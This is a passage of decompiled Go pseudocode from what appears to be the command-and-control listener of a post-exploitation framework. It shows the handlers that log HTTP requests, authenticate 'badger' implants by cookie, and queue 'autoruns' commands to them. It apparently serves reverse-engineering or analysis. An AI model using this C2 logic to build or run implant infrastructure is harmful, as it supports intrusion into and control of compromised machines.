  v82 = ($9EF135288FA6F8FE276C01F38990CE91 *)runtime.newobject(&RTYPE_$9EF135288FA6F8FE276C01F38990CE91);
  v82->.F = (uintptr)main.deauth_badger_handler.func2;
  if ( dword_B89DB0 != 0 )
  {
    v43 = runtime.gcWriteBarrier1();
    v42 = (void *)v55;
    *v43 = (void *)v55;
  }
  else
  {
    v42 = (void *)v55;
  }
  v82->.autotmp_26 = v42;
  return runtime.newproc(v82);
}


/* ---- main.deauth_badger_handler.func1  @ ./brute_listener_api.go:1970  ---- */


/* ---- main.deauth_badger_handler.func2  @ ./brute_listener_api.go:1987  ---- */


/* ---- main.x_forwarded_for_logger  @ ./brute_listener_api.go:1990  ---- */
// main.x_forwarded_for_logger
__int64 __golang main.x_forwarded_for_logger(__int64 a1, __int64 a2, __int64 a3)
{
  __int64 v3; // r14
  __int64 v4; // rdx
  __int64 result; // rax
  __int64 v6; // rdx
  __int64 v7; // rsi
  __int64 v8; // [rsp+38h] [rbp-C0h]
  __int64 v9; // [rsp+40h] [rbp-B8h]
  __int64 v10; // [rsp+48h] [rbp-B0h]
  __int64 v11; // [rsp+50h] [rbp-A8h]
  __int64 v12; // [rsp+58h] [rbp-A0h]
  _QWORD v13[6]; // [rsp+60h] [rbp-98h] BYREF
  _QWORD v14[13]; // [rsp+90h] [rbp-68h] BYREF
  __int64 v15; // [rsp+100h] [rbp+8h]
  __int64 v16; // [rsp+100h] [rbp+8h]
  __int64 v17; // [rsp+108h] [rbp+10h]
  __int64 v18; // [rsp+108h] [rbp+10h]
  __int64 v19; // [rsp+110h] [rbp+18h]
  _2__QWORDs v20; // 0:kr00_16.16
  _2__QWORDs v21; // 0:kr10_16.16

  while ( (unsigned __int64)v14 <= *(_QWORD *)(v3 + 16) )
  {
    v16 = a1;
    v18 = a2;
    v19 = a3;
    runtime.morestack_noctxt(a1);
    a1 = v16;
    a2 = v18;
    a3 = v19;
  }
  v15 = a1;
  v17 = a2;
  v4 = *(_QWORD *)(a3 + 56);
  memset(v14, 0, 96);
  result = runtime.mapiterinit(&`RTYPE_net/http.Header`, v4, v14);
  while ( v14[0] != 0 )
  {
    v12 = *(_QWORD *)v14[0];
    v10 = *(_QWORD *)(v14[0] + 8LL);
    v8 = *(_QWORD *)(v14[1] + 8LL);
    v11 = *(_QWORD *)v14[1];
    v9 = *(_QWORD *)(v14[1] + 16LL);
    strings.ToUpper(*(_QWORD *)v14[0]);
    if ( strings.Index(15, v7, v6, "X-FORWARDED-FOR") >= 0 && v8 != 0 )
    {
      v13[0] = &RTYPE_string;
      v13[1] = runtime.convTstring(v15, v17);
      v13[2] = &RTYPE_string;
      v13[3] = runtime.convTstring(v12, v10);
      v13[4] = &`RTYPE_[]string`;
      v13[5] = runtime.convTslice(v11, v8, v9);
      v20 = fmt.Sprintf("[+] %s (%s): %s\n", 16, v13, 3, 3);
      v21 = runtime.concatstring2(
              0,
              v20._0,
              v20._1,
              "---------------------------------------------------------------------------------->\n",
              84);
      return main.badger_logger(v21._0, v21._1, &unk_84C144, 3, 1);
    }
    result = runtime.mapiternext(v14);
  }
  return result;
}


/* ---- main.root_uri_handler  @ ./brute_listener_api.go:2002  ---- */
// main.root_uri_handler
__int64 __golang main.root_uri_handler(__int64 a1, __int64 a2, _QWORD *a3)
{
  __int64 v3; // r14
  __int64 v4; // rax
  __int64 v5; // rax
  __int64 v6; // rax
  __int64 v7; // rax
  __int64 v8; // rsi
  __int64 v9; // rsi
  __int64 v10; // rsi
  __int64 v11; // rax
  __int64 v12; // rdx
  __int64 v13; // rax
  __int64 i; // rcx
  __int64 v15; // rax
  __int64 v16; // rbx
  __int64 v17; // rax
  __int64 v18; // rax
  __int64 v19; // rax
  __int64 v20; // rax
  __int64 v21; // rdx
  __int64 v22; // rsi
  __int64 v23; // rdx
  __int64 v24; // rbx
  __int64 v25; // rax
  __int64 v26; // rax
  __int64 v27; // rax
  void **v28; // r11
  _QWORD *v29; // rax
  void *v30; // rdx
  _QWORD *v31; // rax
  void *v32; // rdx
  _QWORD *v33; // rax
  void *v34; // rcx
  _QWORD *v35; // rax
  __int64 v36; // rdx
  void **v37; // r11
  uint8 *str; // rbx
  unsigned __int32 v39; // esi
  __int64 v40; // rax
  uint8 *v41; // rcx
  void **v42; // r11
  void *v43; // rcx
  void **v44; // r11
  __int64 v46; // rax
  __int64 v47; // rbx
  __int64 v48; // [rsp+58h] [rbp-1B0h]
  __int64 v49; // [rsp+60h] [rbp-1A8h]
  __int64 v50; // [rsp+70h] [rbp-198h]
  _QWORD v51[2]; // [rsp+90h] [rbp-178h] BYREF
  __int64 v52; // [rsp+A0h] [rbp-168h]
  __int64 v53; // [rsp+A8h] [rbp-160h]
  void *v54; // [rsp+B0h] [rbp-158h]
  __int64 v55; // [rsp+B8h] [rbp-150h]
  __int64 v56; // [rsp+C0h] [rbp-148h]
  uint8 *v57; // [rsp+C8h] [rbp-140h]
  __int128 v58; // [rsp+D0h] [rbp-138h] BYREF
  __int128 v59; // [rsp+E0h] [rbp-128h] BYREF
  __int128 v60; // [rsp+F0h] [rbp-118h] BYREF
  __int128 v61; // [rsp+100h] [rbp-108h] BYREF
  __int128 v62; // [rsp+110h] [rbp-F8h]
  _QWORD v63[12]; // [rsp+120h] [rbp-E8h] BYREF
  _2__QWORDs v64[8]; // [rsp+180h] [rbp-88h] BYREF
  __int64 v65; // [rsp+210h] [rbp+8h]
  __int64 v66; // [rsp+210h] [rbp+8h]
  __int64 v67; // [rsp+218h] [rbp+10h]
  __int64 v68; // [rsp+218h] [rbp+10h]
  _QWORD *v69; // [rsp+220h] [rbp+18h]
  _QWORD *v70; // [rsp+220h] [rbp+18h]
  `struct { F uintptr; .autotmp_24 string }` *`p_struct { F uintptr; .autotmp_24 string }`; // 0:rax.8
  $7FA41CED2F2109B93AD850E95583DB03 *v72; // 0:rax.8
  _2__QWORDs v73; // 0:kr00_16.16
  _2__QWORDs v74; // 0:kr10_16.16
  _2__QWORDs v75; // 0:kr20_16.16
  _2__QWORDs v76; // 0:kr30_16.16
  string v77; // 0:kr60_16.16
  _2__QWORDs v78; // 0:kr70_16.16
  _2__QWORDs v79; // 0:kr80_16.16
  string v80; // 0:kr90_16.16
  _2__QWORDs v81; // 0:krA0_16.16
  _2__QWORDs v82; // 0:krB0_16.16
  _2__QWORDs v83; // 0:krC0_16.16
  _2__QWORDs v84; // 0:krD0_16.16
  string v85; // 0:kr100_16.16
  _2__QWORDs v86; // 0:kr110_16.16
  _2__QWORDs v87; // 0:kr120_16.16
  _2__QWORDs v88; // 0:kr130_16.16
  _2__QWORDs v89; // 0:kr140_16.16
  _2__QWORDs v90; // 0:kr150_16.16
  _2__QWORDs v91; // 0:kr180_16.16
  _2__QWORDs v92; // 0:kr190_16.16
  _2__QWORDs v93; // 0:kr1A0_16.16
  _2__QWORDs v94; // 0:kr1B0_16.16
  _2__QWORDs v95; // 0:kr200_16.16
  _3__QWORDs v96; // 0:kr1C0_24.24
  _3__QWORDs v97; // 0:kr1E8_24.24
  _4__QWORDs All; // 0:kr160_32.32
  string v99; // 0:rbx.8,8:rcx.8
  time.Time v100; // 0:rax.8,8:rbx.8,16:rcx.8
  time.Time v101; // 0:rax.8,8:rbx.8,16:rcx.8

  while ( (unsigned __int64)v51 <= *(_QWORD *)(v3 + 16) )
  {
    v66 = a1;
    v68 = a2;
    v70 = a3;
    runtime.morestack_noctxt(a1);
    a1 = v66;
    a2 = v68;
    a3 = v70;
  }
  v69 = a3;
  v67 = a2;
  v65 = a1;
  v60 = 0;
  v4 = runtime.convTstring(*a3, a3[1]);
  *(_QWORD *)&v60 = &RTYPE_string;
  *((_QWORD *)&v60 + 1) = v4;
  v73 = fmt.Sprintf("[+] Verb: %s\n", 13, &v60, 1, 1);
  v57 = (uint8 *)v73._0;
  v59 = 0;
  v5 = runtime.convTstring(v69[22], v69[23]);
  *(_QWORD *)&v59 = &RTYPE_string;
  *((_QWORD *)&v59 + 1) = v5;
  v74 = fmt.Sprintf("[+] Remote Address: %s\n", 23, &v59, 1, 1);
  v56 = v74._0;
  v58 = 0;
  v6 = runtime.convTstring(v69[24], v69[25]);
  *(_QWORD *)&v58 = &RTYPE_string;
  *((_QWORD *)&v58 + 1) = v6;
  v75 = fmt.Sprintf("[+] Request URI: %s\n", 20, &v58, 1, 1);
  v76 = runtime.concatstring4(0, unk_90EFF0, 1, v57, v73._1, v56, v74._1, v75._0, v75._1);
  v53 = v76._0;
  v100 = (time.Time)time.Now(v76._0);
  v77 = time.Time.String(v100);
  v58 = 0;
  v7 = runtime.convTstring(v77.str, v77.len);
  *(_QWORD *)&v58 = &RTYPE_string;
  *((_QWORD *)&v58 + 1) = v7;
  v78 = fmt.Sprintf("[t] %s\n", 7, &v58, 1, 1);
  memset(v64, 0, sizeof(v64));
  v64[0] = v78;
  v64[1]._0 = "[r] ";
  v64[1]._1 = 4;
  v8 = v69[23];
  v64[2]._0 = v69[22];
  v64[2]._1 = v8;
  v64[3]._0 = " => ";
  v64[3]._1 = 4;
  v9 = v69[1];
  v64[4]._0 = *v69;
  v64[4]._1 = v9;
  v64[5]._0 = &unk_910A68;
  v64[5]._1 = 1;
  v10 = v69[25];
  v64[6]._0 = v69[24];
  v64[6]._1 = v10;
  v64[7]._0 = unk_90EFF0;
  v64[7]._1 = 1;
  v79 = runtime.concatstrings(0, v64, 8, 8);
  v54 = (void *)v79._0;
  v99.str = (uint8 *)"User-Agent";
  v99.len = 10;
  v80 = `net/textproto.MIMEHeader.Get`((`net/textproto.MIMEHeader`)v69[7], v99);
  v58 = 0;
  v11 = runtime.convTstring(v80.str, v80.len);
  *(_QWORD *)&v58 = &RTYPE_string;
  *((_QWORD *)&v58 + 1) = v11;
  v81 = fmt.Sprintf("[u] %s\n", 7, &v58, 1, 1);
  v82 = runtime.concatstring2(0, v54, v79._1, v81._0, v81._1);
  v54 = (void *)v82._0;
  v12 = v69[7];
  memset(v63, 0, sizeof(v63));
  runtime.mapiterinit(&`RTYPE_net/http.Header`, v12, v63);
  v13 = v76._1;
  for ( i = v53; ; i = v53 )
  {
    v50 = v13;
    v53 = i;
    if ( v63[0] == 0 )
      break;
    v15 = *(_QWORD *)v63[0];
    v51[0] = *(_QWORD *)v63[1];
    v48 = *(_QWORD *)(v63[1] + 8LL);
    v16 = *(_QWORD *)(v63[0] + 8LL);
    v49 = *(_QWORD *)(v63[1] + 16LL);
    v61 = 0;
    v62 = 0;
    v17 = runtime.convTstring(v15, v16);
    *(_QWORD *)&v61 = &RTYPE_string;
    *((_QWORD *)&v61 + 1) = v17;
    v18 = runtime.convTslice(v51[0], v48, v49);
    *(_QWORD *)&v62 = &`RTYPE_[]string`;
    *((_QWORD *)&v62 + 1) = v18;
    v83 = fmt.Sprintf("[+] %s: %s\n", 11, &v61, 2, 2);
    v84 = runtime.concatstring2(0, v53, v50, v83._0, v83._1);
    v53 = v84._0;
    runtime.mapiternext(v63);
    v13 = v84._1;
  }
  v101 = (time.Time)time.Now(v13);
  v85 = time.Time.String(v101);
  v58 = 0;
  v19 = runtime.convTstring(v85.str, v85.len);
  *(_QWORD *)&v58 = &RTYPE_string;
  *((_QWORD *)&v58 + 1) = v19;
  v86 = fmt.Sprintf("[+] Time: %s\n", 13, &v58, 1, 1);
  v57 = (uint8 *)v86._0;
  v59 = 0;
  v20 = runtime.convTstring(v69[3], v69[4]);
  *(_QWORD *)&v59 = &RTYPE_string;
  *((_QWORD *)&v59 + 1) = v20;
  v87 = fmt.Sprintf("[+] Protocol: %s\n", 17, &v59, 1, 1);
  v88 = runtime.concatstring3(0, v53, v50, v57, v86._1, v87._0, v87._1);
  v46 = v88._0;
  v47 = v88._1;
  v53 = v88._0;
  v21 = v69[1];
  v22 = *v69;
  if ( v21 == 3 )
  {
    if ( *(_WORD *)v22 == 17735 && *(_BYTE *)(v22 + 2) == 84 )
    {
      v59 = 0;
      v23 = v69[18];
      *(_QWORD *)&v59 = &`RTYPE_net/url.Values`;
      *((_QWORD *)&v59 + 1) = v23;
      v89 = fmt.Sprintf("[+] Get Form: %s\n", 17, &v59, 1, 1);
      v90 = runtime.concatstring2(0, v53, v88._1, v89._0, v89._1);
      v46 = v90._0;
      v47 = v90._1;
    }
  }
  else if ( v21 == 4 && *(_DWORD *)v22 == 1414745936 )
  {
    v24 = v69[8];
    v57 = (uint8 *)v69[9];
    v25 = runtime.convI2I(&RTYPE_io.Reader, v24);
    All = io.ReadAll(v25, v57);
    if ( All._3 != 0 )
    {
      v47 = v88._1;
      v46 = v53;
    }
    else
    {
      v59 = 0;
      v26 = runtime.convTslice(All._0, All._1, All._2);
      *(_QWORD *)&v59 = &`RTYPE_[]uint8`;
      *((_QWORD *)&v59 + 1) = v26;
      v91 = fmt.Sprintf("[+] Post Body:\n%s\n", 18, &v59, 1, 1);
      v92 = runtime.concatstring2(0, v53, v88._1, v91._0, v91._1);
      v46 = v92._0;
      v47 = v92._1;
    }
  }
  v93 = runtime.concatstring2(
          0,
          v46,
          v47,
          "---------------------------------------------------------------------------------->\n",
          84);
  main.badger_logger(v93._0, v93._1, &unk_84C144, 3, 1);
  if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
    `sync.(*Mutex).lockSlow`(&stru_B898E8);
  qword_B59778 = v82._1;
  if ( dword_B89DB0 != 0 )
  {
    v28 = runtime.gcWriteBarrier2();
    v27 = (__int64)v54;
    *v28 = v54;
    v28[1] = (void *)qword_B59770;
  }
  else
  {
    v27 = (__int64)v54;
  }
  qword_B59770 = v27;
  v52 = runtime.makemap_small(v27);
  v29 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v52, "access", 6);
  *v29 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v30 = (void *)v29[1];
    *runtime.gcWriteBarrier1() = v30;
  }
  v29[1] = &unk_B2D6C8;
  v31 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v52, "status", 6);
  *v31 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v32 = (void *)v31[1];
    *runtime.gcWriteBarrier1() = v32;
  }
  v31[1] = &unk_B2D6C8;
  v33 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v52, "task", 4);
  *v33 = &RTYPE_int;
  if ( dword_B89DB0 != 0 )
  {
    v34 = (void *)v33[1];
    *runtime.gcWriteBarrier1() = v34;
  }
  v33[1] = &unk_910A60;
  v55 = runtime.convTstring(qword_B59770, qword_B59778);
  v35 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v52, &unk_84C144, 3);
  *v35 = &RTYPE_string;
  if ( dword_B89DB0 != 0 )
  {
    v37 = runtime.gcWriteBarrier2();
    v36 = v55;
    *v37 = (void *)v55;
    v37[1] = (void *)v35[1];
  }
  else
  {
    v36 = v55;
  }
  v35[1] = v36;
  str = sPageNotFound.str;
  v39 = __sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
  if ( v39 != 0 )
  {
    v51[1] = str;
    `sync.(*Mutex).unlockSlow`(&stru_B898E8, v39);
  }
  v96 = runtime.stringtoslicebyte(0);
  v97 = ((_3__QWORDs (__golang *)(__int64, _QWORD, _QWORD, _QWORD))*(_QWORD *)(v65 + 32))(v67, v96._0, v96._1, v96._2);
  if ( v97._1 != 0 )
  {
    v95 = ((_2__QWORDs (__golang *)(_QWORD))*(_QWORD *)(v97._1 + 24LL))(v97._2);
    v59 = 0;
    v40 = runtime.convTstring(v95._0, v95._1);
    *(_QWORD *)&v59 = &RTYPE_string;
    *((_QWORD *)&v59 + 1) = v40;
    v94 = fmt.Sprintf("Websocket error: %s", 19, &v59, 1, 1);
    v57 = (uint8 *)v94._0;
    `p_struct { F uintptr; .autotmp_24 string }` = (`struct { F uintptr; .autotmp_24 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_24 string }`);
    `p_struct { F uintptr; .autotmp_24 string }`->.F = (uintptr)main.root_uri_handler.func1;
    `p_struct { F uintptr; .autotmp_24 string }`->.autotmp_24.len = v94._1;
    if ( dword_B89DB0 != 0 )
    {
      v42 = runtime.gcWriteBarrier1();
      v41 = v57;
      *v42 = v57;
    }
    else
    {
      v41 = v57;
    }
    `p_struct { F uintptr; .autotmp_24 string }`->.autotmp_24.str = v41;
    runtime.newproc(`p_struct { F uintptr; .autotmp_24 string }`);
  }
  v72 = ($7FA41CED2F2109B93AD850E95583DB03 *)runtime.newobject(&RTYPE_$7FA41CED2F2109B93AD850E95583DB03);
  v72->.F = (uintptr)main.root_uri_handler.func2;
  if ( dword_B89DB0 != 0 )
  {
    v44 = runtime.gcWriteBarrier1();
    v43 = (void *)v52;
    *v44 = (void *)v52;
  }
  else
  {
    v43 = (void *)v52;
  }
  v72->.autotmp_25 = v43;
  return runtime.newproc(v72);
}


/* ---- main.root_uri_handler.func1  @ ./brute_listener_api.go:2047  ---- */


/* ---- main.root_uri_handler.func2  @ ./brute_listener_api.go:2050  ---- */


/* ---- main.dns_payload_body_handler  @ ./brute_listener_api.go:2053  ---- */
// main.dns_payload_body_handler
_4__QWORDs __golang main.dns_payload_body_handler(
        __int64 a1,
        __int64 a2,
        __int64 a3,
        __int64 a4,
        __int64 a5,
        __int64 a6,
        __int64 a7,
        __int64 a8,
        __int64 a9,
        __int64 a10,
        __int64 a11,
        __int64 a12,
        __int64 a13)
{
  __int64 v13; // r14
  `map[string]interface {}` badger_post_data; // rax
  unsigned __int8 v15; // di
  char *v16; // rbx
  unsigned __int64 v17; // rcx
  char v18; // al
  __int64 v19; // r13
  __int64 v20; // r15
  unsigned __int32 v21; // edx
  __int64 v22; // rdx
  __int64 *v26; // rdx
  unsigned __int32 v27; // edx
  _QWORD *v28; // rax
  __int64 v29; // rax
  RTYPE *v30; // rdx
  __int64 v31; // rbx
  unsigned __int32 v32; // esi
  __int64 v33; // r11
  __int64 v34; // rax
  _QWORD *v35; // rax
  _QWORD *v36; // rax
  __int64 v37; // rcx
  void **v38; // r11
  _QWORD *v39; // rax
  _QWORD *v40; // rax
  __int64 v41; // rcx
  void **v42; // r11
  _QWORD *v43; // rax
  _QWORD *v44; // rax
  __int64 v45; // rsi
  void **v46; // r11
  _QWORD *v47; // rax
  _QWORD *v48; // rax
  void *v49; // rcx
  _QWORD *v50; // rax
  __int64 v51; // rdx
  void **v52; // r11
  _QWORD *v53; // rax
  _QWORD *v54; // rax
  __int64 v55; // rbx
  __int64 v56; // rax
  __int64 v57; // rcx
  __int64 v58; // rdi
  _QWORD *v59; // rax
  void *v60; // rcx
  void **v61; // r11
  _QWORD *v62; // rax
  void *v63; // rdx
  _QWORD *v64; // rax
  void *v65; // rdx
  _QWORD *v66; // rax
  void *v67; // rdx
  _QWORD *v68; // rax
  __int64 v69; // rsi
  void **v70; // r11
  _QWORD *v71; // rax
  _QWORD *v72; // rax
  __int64 *v73; // rcx
  __int64 v74; // rbx
  void *v75; // rcx
  void **v76; // r11
  __int64 v77; // r11
  __int64 v78; // rax
  __int64 v79; // rbx
  void *v80; // rcx
  __int64 v81; // rdi
  __int64 v82; // rsi
  __int64 v83; // r8
  unsigned __int64 v84; // rbx
  char v85; // bl
  __int64 v86[32]; // [rsp+10h] [rbp-548h] BYREF
  char v87; // [rsp+11Eh] [rbp-43Ah]
  unsigned __int8 v88; // [rsp+11Fh] [rbp-439h]
  unsigned __int64 v89; // [rsp+120h] [rbp-438h]
  __int64 v90; // [rsp+128h] [rbp-430h]
  __int64 v91; // [rsp+130h] [rbp-428h]
  __int64 v92; // [rsp+138h] [rbp-420h]
  RTYPE *v93; // [rsp+140h] [rbp-418h]
  __int64 v94; // [rsp+148h] [rbp-410h]
  __int64 v95; // [rsp+150h] [rbp-408h]
  unsigned __int64 v96; // [rsp+158h] [rbp-400h]
  __int64 v97; // [rsp+160h] [rbp-3F8h]
  __int64 v98; // [rsp+168h] [rbp-3F0h]
  __int64 v99; // [rsp+170h] [rbp-3E8h]
  __int64 v100; // [rsp+178h] [rbp-3E0h]
  __int64 v101; // [rsp+180h] [rbp-3D8h]
  __int64 v102; // [rsp+188h] [rbp-3D0h]
  __int64 v103; // [rsp+190h] [rbp-3C8h]
  __int64 *v104; // [rsp+198h] [rbp-3C0h]
  void *v105; // [rsp+1A0h] [rbp-3B8h]
  void *v106; // [rsp+1A8h] [rbp-3B0h]
  __int64 v107; // [rsp+1B0h] [rbp-3A8h]
  __int64 v108; // [rsp+1B8h] [rbp-3A0h]
  char *v109; // [rsp+1C0h] [rbp-398h]
  __int64 v110; // [rsp+1C8h] [rbp-390h]
  __int64 v111; // [rsp+1D0h] [rbp-388h]
  __int64 v112; // [rsp+1D8h] [rbp-380h]
  __int64 v113; // [rsp+1E0h] [rbp-378h]
  __int64 v114; // [rsp+1E8h] [rbp-370h]
  __int64 v115; // [rsp+1F0h] [rbp-368h]
  __int64 v116; // [rsp+1F8h] [rbp-360h]
  __int64 v117; // [rsp+200h] [rbp-358h]
  __int64 v118; // [rsp+208h] [rbp-350h]
  __int64 v119; // [rsp+210h] [rbp-348h]
  __int64 v120; // [rsp+218h] [rbp-340h]
  __int64 v121; // [rsp+220h] [rbp-338h]
  _QWORD v122[2]; // [rsp+228h] [rbp-330h] BYREF
  time.Time v123; // [rsp+238h] [rbp-320h]
  __int128 v124; // [rsp+250h] [rbp-308h]
  __int128 v125; // [rsp+260h] [rbp-2F8h]
  __int128 v126; // [rsp+270h] [rbp-2E8h]
  __int128 v127; // [rsp+280h] [rbp-2D8h]
  __int128 v128; // [rsp+290h] [rbp-2C8h]
  __int128 v129; // [rsp+2A0h] [rbp-2B8h]
  __int128 v130; // [rsp+2B0h] [rbp-2A8h]
  __int128 v131; // [rsp+2C0h] [rbp-298h]
  __int128 v132; // [rsp+2D0h] [rbp-288h]
  __int128 v133; // [rsp+2E0h] [rbp-278h]
  __int128 v134; // [rsp+2F0h] [rbp-268h]
  __int128 v135; // [rsp+300h] [rbp-258h]
  _QWORD v136[12]; // [rsp+310h] [rbp-248h] BYREF
  _BYTE v137[320]; // [rsp+370h] [rbp-1E8h] BYREF
  _BYTE v138[168]; // [rsp+4B0h] [rbp-A8h]
  __int64 v149; // [rsp+5D0h] [rbp+78h]
  __int64 v150; // [rsp+5D8h] [rbp+80h]
  __int64 v151; // [rsp+5E0h] [rbp+88h]
  __int64 v152; // [rsp+5E8h] [rbp+90h]
  __int64 v153; // [rsp+5F0h] [rbp+98h]
  $B511AA0DF70ACE55A859CF99931F00A8 *v155; // 0:rax.8
  string v156; // 0:rdi.16
  string v157; // 0:kr2F0_16.16
  _3__QWORDs v158; // 0:kr00_24.24
  time.Time v159; // 0:kr288_24.24
  _3__QWORDs v160; // 0:kr320_24.24
  _3__QWORDs v161; // 0:kr360_24.24
  _5__QWORDs v162; // 0:kr260_40.40
  _7__QWORDs v163; // 0:kr2A8_56.56
  _8__QWORDs__QWORD_x32 v164; // 0:kr120_320.320
  time.Time v165; // 0:rax.8,8:rbx.8,16:rcx.8
  _4__QWORDs result; // 0:rax.8,8:rbx.8,16:rcx.8,24:rdi.8

  while ( (unsigned __int64)&v86[16] <= *(_QWORD *)(v13 + 16) )
  {
    v149 = a1;
    v150 = a2;
    v151 = a3;
    v152 = a4;
    v153 = a5;
    runtime.morestack_noctxt(a1);
    a1 = v149;
    a2 = v150;
    a3 = v151;
    a4 = v152;
    a5 = v153;
  }
  v149 = a1;
  v153 = a5;
  v152 = a4;
  badger_post_data = main.extract_badger_post_data(a1, a2, a3, (__int64)&unk_84C147, 3);
  if ( badger_post_data == nullptr )
  {
    result._0 = 0;
    result._1 = 0;
    result._2 = 0;
    result._3 = 0;
    return result;
  }
  v110 = main.parsePivotLoop((__int64)badger_post_data, 0, 0);
  v88 = v15;
  v109 = v16;
  v96 = v17;
  memset(&v137[160], 0, 160);
  v128 = 0;
  v129 = 0;
  v130 = 0;
  v131 = 0;
  v164 = main.parse_badger_entry(v110);
  qmemcpy(v86, v164._8, sizeof(v86));
  qmemcpy(&v137[160], v86, 160);
  v128 = *(_OWORD *)&v164._8[20];
  v129 = *(_OWORD *)&v164._8[22];
  v130 = *(_OWORD *)&v164._8[24];
  v131 = *(_OWORD *)&v164._8[26];
  qmemcpy(v138, v86, 160);
  v132 = *(_OWORD *)&v164._8[20];
  v133 = *(_OWORD *)&v164._8[22];
  v134 = *(_OWORD *)&v164._8[24];
  v135 = *(_OWORD *)&v164._8[26];
  qmemcpy(v137, v86, 160);
  v124 = *(_OWORD *)&v164._8[20];
  v125 = *(_OWORD *)&v164._8[22];
  v126 = *(_OWORD *)&v164._8[24];
  v127 = *(_OWORD *)&v164._8[26];
  if ( v164._8[30] != 0 )
    goto LABEL_56;
  v95 = v164._7;
  v103 = v164._6;
  v102 = v164._4;
  v121 = v164._3;
  v114 = v86[28];
  v100 = v86[29];
  v120 = v164._5;
  v18 = main.verifyBadgerEntryAuth((__int64)&a10, v86[28], v86[29]);
  if ( v95 == 1 )
  {
    if ( v18 != 0 )
    {
      v162 = net.SplitHostPort(v152, v153);
      v78 = v162._0;
      v79 = v162._1;
      qmemcpy(v86, v137, 160);
      if ( v162._4 != 0 )
      {
        v79 = 0;
        v78 = 0;
      }
      v163 = main.process_badger_authentication(
               v88,
               v109,
               v96,
               v78,
               v79,
               (__int64)&unk_84C147,
               3,
               &a10,
               v110,
               v86[0],
               v86[1],
               v86[2],
               v86[3],
               v86[4],
               v86[5],
               v86[6],
               v86[7],
               v86[8],
               v86[9],
               v86[10],
               v86[11],
               v86[12],
               v86[13],
               v86[14],
               v86[15],
               v86[16],
               v86[17],
               v86[18],
               v86[19]);
      v80 = (void *)v163._2;
      v81 = v163._3;
      v82 = v163._4;
      v83 = v163._5;
      if ( LOBYTE(v163._6) != 0 )
      {
        v101 = v163._5;
        v113 = v163._0;
        v99 = v163._1;
        v106 = (void *)v163._2;
        v92 = v163._3;
        v115 = v163._4;
        if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
        {
          `sync.(*Mutex).lockSlow`(&stru_B898E8);
          v80 = v106;
          v82 = v115;
          v81 = v92;
          v83 = v101;
        }
        v19 = qword_B59A70;
        v108 = qword_B59A70;
        v20 = qword_B59A78;
        v94 = qword_B59A78;
        v21 = __sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
        if ( v21 != 0 )
        {
          `sync.(*Mutex).unlockSlow`(&stru_B898E8, v21);
          v80 = v106;
          v82 = v115;
          v81 = v92;
          v83 = v101;
          v19 = v108;
          v20 = v94;
        }
        v22 = 0;
        while ( v22 < v20 )
        {
          v97 = v22;
          main.parse_bgr_cmd(
            (__int64)"autoruns",
            8,
            v80,
            v81,
            *(const char **)(v19 + 16 * v22),
            *(_QWORD *)(v19 + 16 * v22 + 8),
            v82,
            v83,
            0);
          v22 = v97 + 1;
          v80 = v106;
          v82 = v115;
          v81 = v92;
          v83 = v101;
          v19 = v108;
          v20 = v94;
        }
        runtime.newproc(off_8956D0);
        v161 = runtime.stringtoslicebyte(0);
        result._0 = v161._0;
        result._1 = v161._1;
        result._2 = v161._2;
        result._3 = 1;
      }
      else
      {
        result._0 = 0;
        result._1 = 0;
        result._2 = 0;
        result._3 = 0;
      }
      return result;
    }
LABEL_56:
    result._0 = 0;
    result._1 = 0;
    result._2 = 0;
    result._3 = 0;
    return result;
  }
  if ( v95 != 3 && v95 != 4 )
    goto LABEL_56;
  v158 = strings.genSplit(v114, v100, &unk_910A90, 1, 0, -1);
  v84 = v158._1;
  v104 = (__int64 *)v158._0;
  v89 = v158._1;
  v90 = v158._2;
  v26 = (__int64 *)v158._0;
  if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
  {
    `sync.(*Mutex).lockSlow`(&stru_B898E8);
    v26 = v104;
    v84 = v89;
  }
  if ( v84 == 0 )
    runtime.panicIndex(0, 0, 0);
  v85 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, qword_B590B0, *v26, v26[1])._1;
  v27 = __sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
  if ( v27 != 0 )
  {
    v87 = v85;
    `sync.(*Mutex).unlockSlow`(&stru_B898E8, v27);
    v85 = v87;
  }
  if ( v85 == 0 )
    goto LABEL_56;
  if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
    `sync.(*Mutex).lockSlow`(&stru_B898E8);
  v28 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, qword_B590B0, *v104, v104[1]);
  if ( (RTYPE *)*v28 != &`RTYPE_map[string]interface {}` )
    runtime.panicdottypeE(*v28, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
  v29 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v28[1], "b_cookie", 8);
  v30 = *(RTYPE **)v29;
  v31 = *(_QWORD *)(v29 + 8);
  v32 = __sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
  if ( v32 != 0 )
  {
    v107 = v31;
    v93 = v30;
    `sync.(*Mutex).unlockSlow`(&stru_B898E8, v32);
    v30 = v93;
    v31 = v107;
  }
  if ( v89 <= 1 )
    runtime.panicIndex(1, v31, 1);
  v33 = v104[3];
  v122[0] = v104[2];
  v122[1] = v33;
  if ( v30 != &RTYPE_string || (unsigned __int8)runtime.efaceeq(v30, v31, v122) == 0 )
    goto LABEL_56;
  v34 = (unsigned int)__sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1);
  if ( (_DWORD)v34 != 0 )
    `sync.(*Mutex).lockSlow`(&stru_B898E8);
